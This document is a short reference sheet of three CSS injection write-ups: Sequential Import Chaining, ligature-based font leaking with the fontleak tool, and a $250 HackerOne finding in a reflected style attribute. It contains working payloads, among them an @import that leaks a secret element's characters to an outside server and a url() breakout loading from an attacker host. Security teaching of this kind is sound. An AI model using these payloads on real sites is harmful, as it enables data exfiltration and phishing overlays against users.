# CSS Injection — Techniques

3 step-by-step write-ups.

## Sequential Import Chaining (SIC)

**Target:** N/A (reference: PATT)

SIC allows an attacker to chain multiple extraction steps without reloading the page:

1. Inject an initial `@import` rule pointing to a staging payload.
2. The staging payload holds the connection open (long-polling) while generating the next specific payload.
3. When a CSS rule matches (e.g., a character is found via `background-image`), the browser makes a request.
4. The server detects this request and generates the next `@import` rule to continue the chain.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Ligatures

**Target:** N/A (reference: PATT)

This technique exploits custom fonts and ligatures. A ligature combines multiple characters into a single glyph. By creating a custom font where specific character sequences (e.g., specific text content) produce a ligature with a huge width, we can detect the change in layout.

1. Create a custom font with ligatures for target strings.
2. Use media queries or scrollbars to detect if the rendered width of the element has changed.

```ps1
docker run -it --rm -p 4242:4242 -e BASE_URL=http://localhost:4242 ghcr.io/adrgs/fontleak:latest
```

Payload example using `fontleak` with a custom selector, parent element, and alphabet.
**Warning**: The CSS selector must match exactly one element in the target page.

```html
<style>@import url("http://localhost:4242/?selector=.secret&parent=head&alphabet=abcdef0123456789");</style>
```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## CSS injection in a country-flag style attribute ($250)

**Target:** HackerOne program (redacted) - /search?q=&country=

**Severity/Bounty:** USD 250

1. Note that `country` is reflected into a style attribute: `GET /search?q=a&country=BR` renders `<div class="language" style="background-image: url(/BR.svg)">`.
2. XSS fails because the value is inside CSS `url()` rather than an HTML context, and Dalfox reports nothing - test the reflection context by hand.
3. Break out of the `url()` and comment out the trailing `.svg)` with CSS comment syntax: `country=);width:100vw;height:100vh;background-image:url(//myserver/minions.png);/*`.
4. The injected declarations take over the element's style, giving full-viewport overlays (phishing/UI redressing) and, with attribute selectors, CSS-based data exfiltration on older browsers.
5. Report as CSS injection (low severity, $250).
Root cause: User input is concatenated inside a CSS `url()` in a style attribute without validation, so a `);...;/*` sequence escapes the value and injects arbitrary declarations.

> Source: https://medium.com/@dsonbacker/a-250-css-injection-my-first-finding-on-hackerone-8863ad253560
